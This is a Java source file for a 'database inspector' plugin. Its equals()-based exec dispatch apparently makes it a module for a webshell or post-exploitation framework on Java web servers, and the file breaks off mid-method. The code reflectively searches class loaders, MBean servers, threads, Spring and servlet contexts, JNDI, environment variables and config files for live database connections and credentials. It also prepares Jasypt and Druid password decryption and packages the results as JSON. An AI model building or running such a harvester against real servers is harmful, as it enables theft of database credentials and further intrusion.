import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.Reader;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.URI;
import java.net.URL;
import java.net.URLClassLoader;
import java.net.URLDecoder;
import java.sql.DriverManager;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Properties;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.GZIPOutputStream;

/**
 * NoOne Site Database Inspector Plugin (db.inspector v1.0.0) for Java 5+ (bytecode 49.0).
 * Compiles to a SINGLE .class file with ZERO inner/anonymous classes and ZERO lambdas.
 * Read-only, best-effort discovery of live DataSources, JNDI bindings, JDBC drivers,
 * environment variables, system properties, framework config files, and local DB files.
 */
public final class DbInspectorPlugin {

    private static final int DEF_MAX_FILES = 64;
    private static final int MAX_MAX_FILES = 256;
    private static final int MAX_SCAN_DEPTH = 4;
    private static final long MAX_CONFIG_FILE_BYTES = 262144L;
    private static final int MAX_CANDIDATES = 128;

    private static final Pattern XML_RESOURCE_PAT = Pattern.compile("<Resource\\b([^>]*)/?>", Pattern.CASE_INSENSITIVE | Pattern.DOTALL);
    private static final Pattern XML_ATTR_PAT = Pattern.compile("([A-Za-z0-9_.:-]+)\\s*=\\s*(?:\"([^\"]*)\"|'([^']*)')");
    private static final Pattern XML_PROP_TAG_PAT = Pattern.compile("<property\\b([^>]*)(?:/>|>([^<]*)</property>)", Pattern.CASE_INSENSITIVE | Pattern.DOTALL);

    private static final String[] KNOWN_DRIVERS = new String[]{
        "org.h2.Driver",
        "org.hsqldb.jdbc.JDBCDriver",
        "org.hsqldb.jdbcDriver",
        "org.apache.derby.jdbc.EmbeddedDriver",
        "org.apache.derby.jdbc.ClientDriver",
        "com.mysql.cj.jdbc.Driver",
        "com.mysql.jdbc.Driver",
        "org.mariadb.jdbc.Driver",
        "org.postgresql.Driver",
        "oracle.jdbc.OracleDriver",
        "oracle.jdbc.driver.OracleDriver",
        "dm.jdbc.driver.DmDriver",
        "org.opengauss.Driver",
        "com.huawei.gaussdb.jdbc.Driver",
        "com.huawei.gauss200.jdbc.Driver",
        "org.sqlite.JDBC",
        "com.kingbase8.Driver",
        "com.kingbase.Driver",
        "com.microsoft.sqlserver.jdbc.SQLServerDriver"
    };

    private static final String[] CLASSPATH_CONFIGS = new String[]{
        "application.properties",
        "application-dev.properties",
        "application-prod.properties",
        "application-local.properties",
        "application-test.properties",
        "application.yml",
        "application-dev.yml",
        "application-prod.yml",
        "application-local.yml",
        "application.yaml",
        "bootstrap.yml",
        "bootstrap.properties",
        "db.properties",
        "jdbc.properties",
        "druid.properties",
        "database.properties",
        "datasource.properties",
        "hibernate.cfg.xml",
        "META-INF/persistence.xml",
        "mybatis-config.xml",
        "context.xml",
        "META-INF/context.xml"
    };

    public boolean equals(Object obj) {
        if (obj == this) {
            return true;
        }
        if (!(obj instanceof Object[])) {
            return false;
        }
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) {
            return false;
        }
        String action = (String) ctx[0];
        if ("close".equals(action)) {
            return true;
        }
        if (!"exec".equals(action) || ctx.length < 3) {
            return false;
        }
        if (ctx[1] instanceof Map && ctx[2] instanceof Map) {
            Map args = (Map) ctx[1];
            Map out = (Map) ctx[2];
            boolean nativeTypes = !(out instanceof Hashtable);
            try {
                dispatch(args, out, nativeTypes);
            } catch (Throwable t) {
                emitError(out, nativeTypes, "inspect_failed", formatThrowable(t));
            }
            return true;
        }
        return false;
    }

    private void dispatch(Map args, Map out, boolean nativeTypes) {
        String action = argStr(args, "a", "inspect").trim().toLowerCase(Locale.ENGLISH);
        if (action.length() == 0) {
            action = "inspect";
        }
        if (!"inspect".equals(action)) {
            emitError(out, nativeTypes, "invalid_argument", "unsupported action: " + action);
            return;
        }
        handleInspect(args, out, nativeTypes);
    }

    private void handleInspect(Map args, Map out, boolean nativeTypes) {
        long t0 = System.currentTimeMillis();
        List roots = normalizeRoots(argRoots(args));
        int maxFiles = clamp(argInt(args, "max_files", DEF_MAX_FILES), 1, MAX_MAX_FILES);

        List candidates = new ArrayList();
        List availableDrivers = new ArrayList();
        List warnings = new ArrayList();
        Map driverJarByClass = new LinkedHashMap();

        List loaders = new ArrayList();
        List webappDirs = new ArrayList();
        List servletContexts = new ArrayList();
        try {
            discoverClassLoadersAndWebapps(loaders, webappDirs, servletContexts, warnings);
        } catch (Throwable t) {
            warnings.add("classloader discovery: " + formatThrowable(t));
        }

        try {
            discoverAvailableDrivers(loaders, availableDrivers, driverJarByClass);
        } catch (Throwable t) {
            warnings.add("driver discovery: " + formatThrowable(t));
        }

        Map decryptCtx = new LinkedHashMap();
        initDecryptContext(decryptCtx, loaders);

        try {
            inspectSpringAndMemoryDataSources(loaders, servletContexts, candidates, decryptCtx, warnings);
        } catch (Throwable t) {
            warnings.add("memory pool inspection: " + formatThrowable(t));
        }

        try {
            inspectJndiDataSources(candidates, warnings);
        } catch (Throwable t) {
            warnings.add("jndi inspection: " + formatThrowable(t));
        }

        try {
            inspectEnvAndSysProps(candidates, decryptCtx);
        } catch (Throwable t) {
            warnings.add("env/sysprop inspection: " + formatThrowable(t));
        }

        int[] scannedCount = new int[]{0};
        int maxVisited = maxFiles * 16;
        if (maxVisited < 512) {
            maxVisited = 512;
        }
        int[] visitedCount = new int[]{0};

        try {
            inspectClasspathConfigs(loaders, roots, maxFiles, scannedCount, candidates, decryptCtx, warnings);
        } catch (Throwable t) {
            warnings.add("classpath config inspection: " + formatThrowable(t));
        }

        try {
            inspectFilesystem(roots, webappDirs, maxFiles, maxVisited, scannedCount, visitedCount, candidates, decryptCtx, warnings);
        } catch (Throwable t) {
            warnings.add("filesystem inspection: " + formatThrowable(t));
        }

        if (roots.isEmpty()) {
            try {
                emitEmbeddedDriverFallbacks(availableDrivers, candidates);
            } catch (Throwable t) {
                warnings.add("embedded driver fallback: " + formatThrowable(t));
            }
        }

        try {
            decryptCandidates(candidates, decryptCtx);
        } catch (Throwable t) {
            warnings.add("credential decryption: " + formatThrowable(t));
        }

        List finalCandidates = finalizeCandidates(candidates, availableDrivers, driverJarByClass, roots);

        StringBuilder sb = new StringBuilder(2048);
        sb.append("{\"kind\":\"site_db_inspection\",\"runtime\":{\"language\":\"java\",\"version\":");
        appendJsonStr(sb, System.getProperty("java.version", ""));
        sb.append(",\"os\":");
        appendJsonStr(sb, System.getProperty("os.name", ""));
        sb.append("},\"candidates\":[");
        for (int i = 0; i < finalCandidates.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            appendCandidateJson(sb, (Map) finalCandidates.get(i));
        }
        sb.append("],\"available_drivers\":[");
        for (int i = 0; i < availableDrivers.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            appendDriverJson(sb, (Map) availableDrivers.get(i));
        }
        sb.append("],\"warnings\":[");
        for (int i = 0; i < warnings.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            appendJsonStr(sb, String.valueOf(warnings.get(i)));
        }
        sb.append("],\"elapsed_ms\":").append(System.currentTimeMillis() - t0).append('}');
        emitSuccess(out, nativeTypes, sb.toString());
    }

    // ==================== ClassLoader & Webapp Discovery ====================

    private static void discoverClassLoadersAndWebapps(List loaders, List webappDirs, List servletContexts, List warnings) {
        try {
            addUniqueLoader(loaders, Thread.currentThread().getContextClassLoader());
        } catch (Throwable ignored) {}
        try {
            addUniqueLoader(loaders, DbInspectorPlugin.class.getClassLoader());
        } catch (Throwable ignored) {}

        // MBeanServer discovery (Tomcat / Jetty / etc.)
        try {
            Class factoryCls = Class.forName("javax.management.MBeanServerFactory");
            Method findMethod = factoryCls.getMethod("findMBeanServer", new Class[]{String.class});
            List servers = (List) findMethod.invoke(null, new Object[]{null});
            if (servers != null) {
                Class objNameCls = Class.forName("javax.management.ObjectName");
                Class queryExpCls = Class.forName("javax.management.QueryExp");
                Object loaderPat = objNameCls.getConstructor(new Class[]{String.class}).newInstance(new Object[]{"*:type=Loader,*"});
                Object webModPat = objNameCls.getConstructor(new Class[]{String.class}).newInstance(new Object[]{"*:j2eeType=WebModule,*"});
                for (int si = 0; si < servers.size(); si++) {
                    Object mbs = servers.get(si);
                    if (mbs == null) continue;
                    Class mbsCls = mbs.getClass();
                    Method queryNames = mbsCls.getMethod("queryNames", new Class[]{objNameCls, queryExpCls});
                    Method getAttr = mbsCls.getMethod("getAttribute", new Class[]{objNameCls, String.class});
                    try {
                        Set names = (Set) queryNames.invoke(mbs, new Object[]{loaderPat, null});
                        if (names != null) {
                            for (Iterator it = names.iterator(); it.hasNext();) {
                                Object on = it.next();
                                try {
                                    Object val = getAttr.invoke(mbs, new Object[]{on, "classLoader"});
                                    if (val instanceof ClassLoader) {
                                        addUniqueLoader(loaders, (ClassLoader) val);
                                    }
                                } catch (Throwable ignored) {}
                            }
                        }
                    } catch (Throwable ignored) {}
                    try {
                        Set names = (Set) queryNames.invoke(mbs, new Object[]{webModPat, null});
                        if (names != null) {
                            for (Iterator it = names.iterator(); it.hasNext();) {
                                Object on = it.next();
                                try {
                                    Object ldr = getAttr.invoke(mbs, new Object[]{on, "loader"});
                                    if (ldr instanceof ClassLoader) {
                                        addUniqueLoader(loaders, (ClassLoader) ldr);
                                    } else if (ldr != null) {
                                        Object cl = invokeNoArg(ldr, "getClassLoader");
                                        if (cl instanceof ClassLoader) {
                                            addUniqueLoader(loaders, (ClassLoader) cl);
                                        }
                                    }
                                } catch (Throwable ignored) {}
                                try {
                                    Object docBase = getAttr.invoke(mbs, new Object[]{on, "docBase"});
                                    if (docBase instanceof String && ((String) docBase).trim().length() > 0) {
                                        addUniqueDir(webappDirs, new File((String) docBase));
                                    }
                                } catch (Throwable ignored) {}
                                try {
                                    Object managed = getAttr.invoke(mbs, new Object[]{on, "managedResource"});
                                    if (managed != null) {
                                        Object sc = invokeNoArg(managed, "getServletContext");
                                        if (sc != null) {
                                            addUniqueObj(servletContexts, sc);
                                            Object realPath = invokeOneStr(sc, "getRealPath", "/");
                                            if (realPath instanceof String && ((String) realPath).trim().length() > 0) {
                                                addUniqueDir(webappDirs, new File((String) realPath));
                                            }
                                        }
                                    }
                                } catch (Throwable ignored) {}
                            }
                        }
                    } catch (Throwable ignored) {}
                    try {
                        Object ctxPat = objNameCls.getConstructor(new Class[]{String.class}).newInstance(new Object[]{"*:type=Context,*"});
                        Set names = (Set) queryNames.invoke(mbs, new Object[]{ctxPat, null});
                        if (names != null) {
                            for (Iterator it = names.iterator(); it.hasNext();) {
                                Object on = it.next();
                                try {
                                    Object managed = getAttr.invoke(mbs, new Object[]{on, "managedResource"});
                                    if (managed != null) {
                                        Object sc = invokeNoArg(managed, "getServletContext");
                                        if (sc != null) addUniqueObj(servletContexts, sc);
                                        Object ldr = invokeNoArg(managed, "getLoader");
                                        Object cl = ldr != null ? invokeNoArg(ldr, "getClassLoader") : null;
                                        if (cl instanceof ClassLoader) addUniqueLoader(loaders, (ClassLoader) cl);
                                    }
                                } catch (Throwable ignored) {}
                            }
                        }
                    } catch (Throwable ignored) {}
                    try {
                        Object jettyPat = objNameCls.getConstructor(new Class[]{String.class}).newInstance(new Object[]{"org.eclipse.jetty.*:*"});
                        Set names = (Set) queryNames.invoke(mbs, new Object[]{jettyPat, null});
                        if (names != null) {
                            for (Iterator it = names.iterator(); it.hasNext();) {
                                Object on = it.next();
                                try {
                                    Object cl = getAttr.invoke(mbs, new Object[]{on, "classLoader"});
                                    if (cl instanceof ClassLoader) addUniqueLoader(loaders, (ClassLoader) cl);
                                } catch (Throwable ignored) {}
                                try {
                                    Object sc = getAttr.invoke(mbs, new Object[]{on, "servletContext"});
                                    if (sc != null) addUniqueObj(servletContexts, sc);
                                } catch (Throwable ignored) {}
                                try {
                                    Object managed = getAttr.invoke(mbs, new Object[]{on, "managedResource"});
                                    if (managed != null) {
                                        Object sc = invokeNoArg(managed, "getServletContext");
                                        if (sc != null) addUniqueObj(servletContexts, sc);
                                        Object cl = invokeNoArg(managed, "getClassLoader");
                                        if (cl instanceof ClassLoader) addUniqueLoader(loaders, (ClassLoader) cl);
                                    }
                                } catch (Throwable ignored) {}
                            }
                        }
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}

        // Tomcat/Jetty/Undertow embedded ServletContexts from ClassLoaders and threads
        for (int i = 0; i < loaders.size(); i++) {
            harvestLoaderServletContexts((ClassLoader) loaders.get(i), servletContexts, loaders);
        }
        try {
            for (int i = 0; i < loaders.size(); i++) {
                ClassLoader cl = (ClassLoader) loaders.get(i);
                if (cl == null) continue;
                try {
                    Class jch = Class.forName("org.eclipse.jetty.server.handler.ContextHandler", false, cl);
                    Object sc = jch.getMethod("getCurrentContext", new Class[0]).invoke(null, new Object[0]);
                    if (sc != null) addUniqueObj(servletContexts, sc);
                } catch (Throwable ignored) {}
                try {
                    Class usrc = Class.forName("io.undertow.servlet.handlers.ServletRequestContext", false, cl);
                    Object cur = usrc.getMethod("current", new Class[0]).invoke(null, new Object[0]);
                    Object dep = cur != null ? invokeNoArg(cur, "getDeployment") : null;
                    Object sc = dep != null ? invokeNoArg(dep, "getServletContext") : null;
                    if (sc != null) addUniqueObj(servletContexts, sc);
                } catch (Throwable ignored) {}
            }
        } catch (Throwable ignored) {}

        // Active threads context classloaders
        try {
            ThreadGroup group = Thread.currentThread().getThreadGroup();
            while (group != null && group.getParent() != null) {
                group = group.getParent();
            }
            if (group != null) {
                int est = group.activeCount() + 16;
                if (est > 512) est = 512;
                Thread[] threads = new Thread[est];
                int n = group.enumerate(threads, true);
                for (int i = 0; i < n && loaders.size() < 32; i++) {
                    if (threads[i] != null) {
                        try {
                            addUniqueLoader(loaders, threads[i].getContextClassLoader());
                        } catch (Throwable ignored) {}
                    }
                }
            }
        } catch (Throwable ignored) {}

        try {
            addUniqueLoader(loaders, ClassLoader.getSystemClassLoader());
        } catch (Throwable ignored) {}

        // Derive webapp dirs from URLClassLoaders (WEB-INF/classes or WEB-INF/lib)
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader cl = (ClassLoader) loaders.get(i);
            if (cl instanceof URLClassLoader) {
                try {
                    URL[] urls = ((URLClassLoader) cl).getURLs();
                    if (urls != null) {
                        for (int u = 0; u < urls.length; u++) {
                            String p = extractPathFromUrl(urls[u]);
                            if (p.length() == 0) continue;
                            File f = new File(p);
                            String norm = p.replace('\\', '/');
                            int wi = norm.indexOf("/WEB-INF/");
                            if (wi > 0) {
                                addUniqueDir(webappDirs, new File(norm.substring(0, wi)));
                                addUniqueDir(webappDirs, new File(norm.substring(0, wi + "/WEB-INF".length())));
                            } else if (f.isDirectory()) {
                                if (new File(f, "application.properties").exists() || new File(f, "application.yml").exists()) {
                                    addUniqueDir(webappDirs, f);
                                }
                            }
                        }
                    }
                } catch (Throwable ignored) {}
            }
        }
    }

    // ==================== Available JDBC Drivers ====================

    private static void discoverAvailableDrivers(List loaders, List availableDrivers, Map driverJarByClass) {
        Map seenDrivers = new LinkedHashMap();

        // 1. DriverManager registered drivers
        try {
            Enumeration en = DriverManager.getDrivers();
            while (en != null && en.hasMoreElements()) {
                Object drv = en.nextElement();
                if (drv == null) continue;
                String clsName = drv.getClass().getName();
                String jarPath = resolveClassJarPath(clsName, drv.getClass().getClassLoader());
                recordDriver(seenDrivers, driverJarByClass, clsName, jarPath);
            }
        } catch (Throwable ignored) {}

        // 2. META-INF/services/java.sql.Driver across all discovered classloaders
        Map seenUrls = new HashMap();
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader cl = (ClassLoader) loaders.get(i);
            if (cl == null) continue;
            try {
                Enumeration urls = cl.getResources("META-INF/services/java.sql.Driver");
                while (urls != null && urls.hasMoreElements()) {
                    URL u = (URL) urls.nextElement();
                    if (u == null) continue;
                    String key = u.toExternalForm();
                    if (seenUrls.containsKey(key)) continue;
                    seenUrls.put(key, Boolean.TRUE);
                    String jarPath = extractJarOrRootFromServiceUrl(u);
                    BufferedReader br = null;
                    try {
                        br = new BufferedReader(new InputStreamReader(u.openStream(), "UTF-8"));
                        String line;
                        while ((line = br.readLine()) != null) {
                            int hash = line.indexOf('#');
                            if (hash >= 0) line = line.substring(0, hash);
                            line = line.trim();
                            if (line.length() > 0) {
                                String resolved = jarPath;
                                if (resolved.length() == 0) {
                                    resolved = resolveClassJarPath(line, cl);
                                }
                                recordDriver(seenDrivers, driverJarByClass, line, resolved);
                            }
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        quietCloseReader(br);
                    }
                }
            } catch (Throwable ignored) {}
        }

        // 3. Probe known JDBC driver classes across loaders
        for (int d = 0; d < KNOWN_DRIVERS.length; d++) {
            String drv = KNOWN_DRIVERS[d];
            if (seenDrivers.containsKey(drv)) continue;
            for (int i = 0; i < loaders.size(); i++) {
                ClassLoader cl = (ClassLoader) loaders.get(i);
                if (cl == null) continue;
                String resPath = drv.replace('.', '/') + ".class";
                try {
                    URL res = cl.getResource(resPath);
                    if (res != null) {
                        recordDriver(seenDrivers, driverJarByClass, drv, extractJarOrClassRoot(res, drv));
                        break;
                    }
                } catch (Throwable ignored) {}
            }
        }

        // 4. Collapse legacy driver aliases when canonical driver is already discovered
        collapseDriverAlias(seenDrivers, driverJarByClass, "org.hsqldb.jdbcDriver", "org.hsqldb.jdbc.JDBCDriver");
        collapseDriverAlias(seenDrivers, driverJarByClass, "oracle.jdbc.driver.OracleDriver", "oracle.jdbc.OracleDriver");
        collapseDriverAlias(seenDrivers, driverJarByClass, "org.apache.derby.jdbc.AutoloadedDriver", "org.apache.derby.jdbc.EmbeddedDriver");

        for (Iterator it = seenDrivers.values().iterator(); it.hasNext();) {
            availableDrivers.add(it.next());
        }
    }

    private static void collapseDriverAlias(Map seenDrivers, Map driverJarByClass, String alias, String canonical) {
        if (!seenDrivers.containsKey(alias) || !seenDrivers.containsKey(canonical)) {
            return;
        }
        Map aliasMap = (Map) seenDrivers.remove(alias);
        Map canonMap = (Map) seenDrivers.get(canonical);
        if (canonMap != null && aliasMap != null) {
            String canonJar = strVal(canonMap.get("jar_path"));
            String aliasJar = strVal(aliasMap.get("jar_path"));
            if (canonJar.length() == 0 && aliasJar.length() > 0) {
                canonMap.put("jar_path", aliasJar);
                driverJarByClass.put(canonical, aliasJar);
            }
        }
    }

    private static void recordDriver(Map seenDrivers, Map driverJarByClass, String clsName, String jarPath) {
        if (clsName == null || clsName.trim().length() == 0) return;
        clsName = clsName.trim();
        if ("com.mysql.fabric.jdbc.FabricMySQLDriver".equals(clsName)) {
            return;
        }
        Map existing = (Map) seenDrivers.get(clsName);
        if (existing != null) {
            String curJar = strVal(existing.get("jar_path"));
            if (curJar.length() == 0 && jarPath != null && jarPath.length() > 0) {
                existing.put("jar_path", jarPath);
                driverJarByClass.put(clsName, jarPath);
            }
            return;
        }
        Map item = new LinkedHashMap();
        item.put("driver_class", clsName);
        item.put("jar_path", jarPath != null ? jarPath : "");
        item.put("engine_hint", inferEngineFromDriver(clsName));
        item.put("backend", "jdbc");
        seenDrivers.put(clsName, item);
        if (jarPath != null && jarPath.length() > 0) {
            driverJarByClass.put(clsName, jarPath);
        }
    }

    // ==================== Live Memory Inspection (Spring / Pools / JPA / MyBatis) ====================

    private static void inspectSpringAndMemoryDataSources(List loaders, List servletContexts, List candidates, Map decryptCtx, List warnings) {
        List appContexts = new ArrayList();
        IdentityHashMap seenCtx = new IdentityHashMap();
        IdentityHashMap seenDs = new IdentityHashMap();
        Map ctxLabels = new IdentityHashMap();

        // 1. Embedded Spring Boot ApplicationShutdownHooks (contexts / closedContexts)
        try {
            Class ash = Class.forName("java.lang.ApplicationShutdownHooks", false, null);
            Field f = ash.getDeclaredField("hooks");
            f.setAccessible(true);
            Object hooks = f.get(null);
            if (hooks instanceof Map) {
                for (Iterator it = ((Map) hooks).keySet().iterator(); it.hasNext();) {
                    Object hook = it.next();
                    if (hook == null || hook.getClass().getName().indexOf("SpringApplicationShutdownHook") < 0) {
                        continue;
                    }
                    IdentityHashMap closedMap = new IdentityHashMap();
                    Object closedObj = readFieldValue(hook, "closedContexts");
                    if (closedObj instanceof java.util.Collection) {
                        for (Iterator cit = ((java.util.Collection) closedObj).iterator(); cit.hasNext();) {
                            Object cc = cit.next();
                            if (cc != null) closedMap.put(cc, Boolean.TRUE);
                        }
                    }
                    Object ctxsObj = readFieldValue(hook, "contexts");
                    if (ctxsObj instanceof java.util.Collection) {
                        for (Iterator cit = ((java.util.Collection) ctxsObj).iterator(); cit.hasNext();) {
                            Object ac = cit.next();
                            if (ac == null || closedMap.containsKey(ac)) continue;
                            if (Boolean.FALSE.equals(invokeNoArg(ac, "isActive"))) continue;
                            addSpringAppContext(ac, "embedded-springboot", seenCtx, appContexts, ctxLabels, loaders);
                        }
                    }
                }
            }
        } catch (Throwable ignored) {}

        // 1b. SpringApplication.shutdownHook static field + LiveBeansView
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader cl = (ClassLoader) loaders.get(i);
            if (cl == null) continue;
            try {
                Class sa = Class.forName("org.springframework.boot.SpringApplication", false, cl);
                Field shField = sa.getDeclaredField("shutdownHook");
                shField.setAccessible(true);
                Object hook = shField.get(null);
                if (hook != null) {
                    IdentityHashMap closedMap = new IdentityHashMap();
                    Object closedObj = readFieldValue(hook, "closedContexts");
                    if (closedObj instanceof java.util.Collection) {
                        for (Iterator cit = ((java.util.Collection) closedObj).iterator(); cit.hasNext();) {
                            Object cc = cit.next();
                            if (cc != null) closedMap.put(cc, Boolean.TRUE);
                        }
                    }
                    Object ctxsObj = readFieldValue(hook, "contexts");
                    if (ctxsObj instanceof java.util.Collection) {
                        for (Iterator cit = ((java.util.Collection) ctxsObj).iterator(); cit.hasNext();) {
                            Object ac = cit.next();
                            if (ac == null || closedMap.containsKey(ac)) continue;
                            if (Boolean.FALSE.equals(invokeNoArg(ac, "isActive"))) continue;
                            addSpringAppContext(ac, "embedded-springboot", seenCtx, appContexts, ctxLabels, loaders);
                        }
                    }
                }
            } catch (Throwable ignored) {}
            try {
                Class lbv = Class.forName("org.springframework.context.support.LiveBeansView", false, cl);
                Object inst = lbv.newInstance();
                Object ctxsObj = readFieldValue(inst, "applicationContexts");
                if (ctxsObj instanceof java.util.Collection) {
                    for (Iterator cit = ((java.util.Collection) ctxsObj).iterator(); cit.hasNext();) {
                        Object ac = cit.next();
                        if (ac != null) addSpringAppContext(ac, "spring-livebeans", seenCtx, appContexts, ctxLabels, loaders);
                    }
                }
            } catch (Throwable ignored) {}
        }

        // 1c. RequestContextHolder (Spring WebMVC)
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader cl = (ClassLoader) loaders.get(i);
            if (cl == null) continue;
            try {
                Class rch = Class.forName("org.springframework.web.context.request.RequestContextHolder", false, cl);
                Object attrs = rch.getMethod("getRequestAttributes", new Class[0]).invoke(null, new Object[0]);
                Object req = attrs != null ? invokeNoArg(attrs, "getRequest") : null;
                if (req != null) {
                    Object dispCtx = invokeOneStr(req, "getAttribute", "org.springframework.web.servlet.DispatcherServlet.CONTEXT");
                    if (dispCtx != null) {
                        addSpringAppContext(dispCtx, "spring-request", seenCtx, appContexts, ctxLabels, loaders);
                    }
                    Object sc = invokeNoArg(req, "getServletContext");
                    if (sc != null) addUniqueObj(servletContexts, sc);
                }
            } catch (Throwable ignored) {}
        }

        // 1d. ContextLoader.getCurrentWebApplicationContext() and static map
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader cl = (ClassLoader) loaders.get(i);
            if (cl == null) continue;
            try {
                Class clCls = Class.forName("org.springframework.web.context.ContextLoader", false, cl);
                try {
                    Method m = clCls.getMethod("getCurrentWebApplicationContext", new Class[0]);
                    Object wac = m.invoke(null, new Object[0]);
                    if (wac != null) {
                        addSpringAppContext(wac, "spring-web", seenCtx, appContexts, ctxLabels, loaders);
                    }
                } catch (Throwable ignored) {}
                try {
                    Field f = clCls.getDeclaredField("currentContextPerThread");
                    f.setAccessible(true);
                    Object mapObj = f.get(null);
                    if (mapObj instanceof Map) {
                        for (Iterator it = ((Map) mapObj).values().iterator(); it.hasNext();) {
                            Object wac = it.next();
                            if (wac != null) {
                                addSpringAppContext(wac, "spring-web", seenCtx, appContexts, ctxLabels, loaders);
                            }
                        }
                    }
                } catch (Throwable ignored) {}
                try {
                    Field f2 = clCls.getDeclaredField("currentContext");
                    f2.setAccessible(true);
                    Object wac = f2.get(null);
                    if (wac != null) {
                        addSpringAppContext(wac, "spring-web", seenCtx, appContexts, ctxLabels, loaders);
                    }
                } catch (Throwable ignored) {}
            } catch (Throwable ignored) {}
        }

        // 1e. Embedded Tomcat / Jetty / Undertow / Netty WebFlux threads
        discoverEmbeddedWebServerContexts(servletContexts, seenCtx, appContexts, ctxLabels, loaders);

        // 2. ServletContext attributes
        for (int i = 0; i < servletContexts.size(); i++) {
            Object sc = servletContexts.get(i);
            if (sc == null) continue;
            String scPath = strVal(invokeNoArg(sc, "getContextPath")).trim();
            String scLabel = scPath.length() > 0 ? ("servlet:" + scPath) : "servlet:/";
            try {
                Object enObj = invokeNoArg(sc, "getAttributeNames");
                if (enObj instanceof Enumeration) {
                    Enumeration en = (Enumeration) enObj;
                    while (en.hasMoreElements()) {
                        String attrName = String.valueOf(en.nextElement());
                        Object val = invokeOneStr(sc, "getAttribute", attrName);
                        if (val == null) continue;
                        String cn = val.getClass().getName();
                        if (attrName.indexOf("WebApplicationContext") >= 0 || attrName.indexOf("FrameworkServlet.CONTEXT") >= 0
                            || cn.indexOf("ApplicationContext") >= 0 || implementsInterface(val.getClass(), "org.springframework.context.ApplicationContext")) {
                            addSpringAppContext(val, scLabel, seenCtx, appContexts, ctxLabels, loaders);
                        } else if (val instanceof javax.sql.DataSource) {
                            inspectDataSourceObject(val, "memory_pool", "servletContext:" + attrName, attrName, seenDs, candidates, 0,
                                "servlet_context", scLabel, attrName);
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }

        // 3. Collect Jasypt / Druid decryptors from discovered ApplicationContexts first
        for (int i = 0; i < appContexts.size(); i++) {
            collectContextDecryptors(appContexts.get(i), decryptCtx);
        }

        // 4. Inspect each discovered ApplicationContext
        for (int i = 0; i < appContexts.size(); i++) {
            Object ctx = appContexts.get(i);
            String label = strVal(ctxLabels.get(ctx));
            try {
                inspectApplicationContext(ctx, label, seenDs, candidates, decryptCtx);
            } catch (Throwable t) {
                warnings.add("spring context inspection: " + formatThrowable(t));
            }
        }
    }

    private static void addSpringAppContext(Object ctx, String labelPrefix, IdentityHashMap seenCtx, List appContexts, Map ctxLabels, List loaders) {
        if (ctx == null || seenCtx.containsKey(ctx)) return;
        seenCtx.put(ctx, Boolean.TRUE);
        appContexts.add(ctx);
        try {
            addUniqueLoader(loaders, ctx.getClass().getClassLoader());
        } catch (Throwable ignored) {}
        String appName = deriveSpringContextLabel(ctx, labelPrefix);
        ctxLabels.put(ctx, appName);
        Object parent = invokeNoArg(ctx, "getParent");
        if (parent != null) {
            addSpringAppContext(parent, labelPrefix + ":parent", seenCtx, appContexts, ctxLabels, loaders);
        }
    }

    private static String deriveSpringContextLabel(Object ctx, String prefix) {
        String pfx = (prefix != null && prefix.length() > 0) ? prefix : "spring";
        String scPath = "";
        try {
            Object sc = invokeNoArg(ctx, "getServletContext");
            if (sc != null) {
                scPath = strVal(invokeNoArg(sc, "getContextPath")).trim();
            }
        } catch (Throwable ignored) {}
        if (scPath.length() > 0) {
            return pfx + ":" + scPath;
        }
        String appName = strVal(invokeNoArg(ctx, "getApplicationName")).trim();
        if (appName.length() > 0) {
            return pfx + ":" + appName;
        }
        String id = strVal(invokeNoArg(ctx, "getId")).trim();
        if (id.length() > 0) {
            return pfx + ":" + id;
        }
        return pfx;
    }

    private static void harvestLoaderServletContexts(ClassLoader cl, List servletContexts, List loaders) {
        IdentityHashMap visited = new IdentityHashMap();
        int hops = 0;
        while (cl != null && !visited.containsKey(cl) && hops++ < 12) {
            visited.put(cl, Boolean.TRUE);
            try {
                Object res = invokeNoArg(cl, "getResources");
                if (res == null) res = readFieldValue(cl, "resources");
                Object ctx = res != null ? invokeNoArg(res, "getContext") : null;
                if (ctx == null && res != null) ctx = readFieldValue(res, "context");
                if (ctx == null) ctx = invokeNoArg(cl, "getContext");
                if (ctx == null) ctx = readFieldValue(cl, "_context");
                if (ctx != null) {
                    Object sc = invokeNoArg(ctx, "getServletContext");
                    if (sc != null) addUniqueObj(servletContexts, sc);
                }
            } catch (Throwable ignored) {}
            try { cl = cl.getParent(); } catch (Throwable ignored) { cl = null; }
        }
    }

    private static void discoverEmbeddedWebServerContexts(List servletContexts, IdentityHashMap seenCtx, List appContexts, Map ctxLabels, List loaders) {
        try {
            ThreadGroup group = Thread.currentThread().getThreadGroup();
            while (group != null && group.getParent() != null) group = group.getParent();
            if (group == null) return;
            int est = group.activeCount() + 16;
            if (est > 512) est = 512;
            Thread[] threads = new Thread[est];
            int n = group.enumerate(threads, true);
            IdentityHashMap visitedGraph = new IdentityHashMap();
            for (int i = 0; i < n; i++) {
                Thread t = threads[i];
                if (t == null) continue;
                try {
                    harvestLoaderServletContexts(t.getContextClassLoader(), servletContexts, loaders);
                } catch (Throwable ignored) {}
                String tn = t.getName();
                String cn = t.getClass().getName();
                if (tn != null && tn.indexOf("ContainerBackgroundProcessor") >= 0) {
                    Object target = readFieldValue(t, "target");
                    if (target == null) target = readFieldValue(t, "runnable");
                    Object outer = target != null ? readFieldValue(target, "this$0") : null;
